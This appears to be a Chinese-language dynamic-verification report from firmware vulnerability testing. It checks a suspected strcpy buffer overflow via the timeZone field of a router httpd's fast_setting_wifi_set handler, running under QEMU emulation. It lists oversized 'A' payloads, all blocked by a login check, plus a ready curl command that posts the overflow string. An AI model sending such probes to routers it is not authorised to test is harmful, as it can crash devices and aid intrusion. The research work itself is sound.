# 动态验证（待人工复核）

- 目标：`/home/vboxuser/ac20-rootfs-clean-20261228e/bin/httpd`
- 架构 / 运行时：mips / chroot+qemu-mips
- 端口：80
- 对照组：no-crash

> `no-listener` 表示服务没起来，**不是**「没有漏洞」；
> `no-crash` 只表示这一发没打出崩溃，也不等于安全；
> `auth-required` 表示被登录页/401/403 挡住，请求没进入业务 handler。

## 链 1 · `form_fast_setting_wifi_set` → strcpy[bof]

- 结论：**动态未验证**
- 源：websGetVar(timeZone) · via `v9` · 端点 `fast_setting_wifi_set`

| 载荷 | 结果 | 细节 |
|---|---|---|
| `timeZone` = `AAAAAAAAAAAAAA…（64B）` | 未验证（需登录/拒绝访问） | 认证挑战（登录重定向/401/403 -> http://192.168.0.1:80/login.html）：请求未进入业务 handler，不能算未崩溃 |
| `timeZone` = `AAAAAAAAAAAAAA…（200B）` | 未验证（需登录/拒绝访问） | 认证挑战（登录重定向/401/403 -> http://192.168.0.1:80/login.html）：请求未进入业务 handler，不能算未崩溃 |
| `timeZone` = `AAAAAAAAAAAAAA…（512B）` | 未验证（需登录/拒绝访问） | 认证挑战（登录重定向/401/403 -> http://192.168.0.1:80/login.html）：请求未进入业务 handler，不能算未崩溃 |
| `timeZone` = `AAAAAAAAAAAAAA…（1024B）` | 未验证（需登录/拒绝访问） | 认证挑战（登录重定向/401/403 -> http://192.168.0.1:80/login.html）：请求未进入业务 handler，不能算未崩溃 |
| `timeZone` = `AAAAAAAAAAAAAA…（2048B）` | 未验证（需登录/拒绝访问） | 认证挑战（登录重定向/401/403 -> http://192.168.0.1:80/login.html）：请求未进入业务 handler，不能算未崩溃 |

```
curl -sS -X POST "http://192.168.0.1:80/goform/fast_setting_wifi_set" -H "Host: 192.168.0.1:80" -H "Content-Type: application/x-www-form-urlencoded" -H "Connection: close" --data "timeZone=AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
```

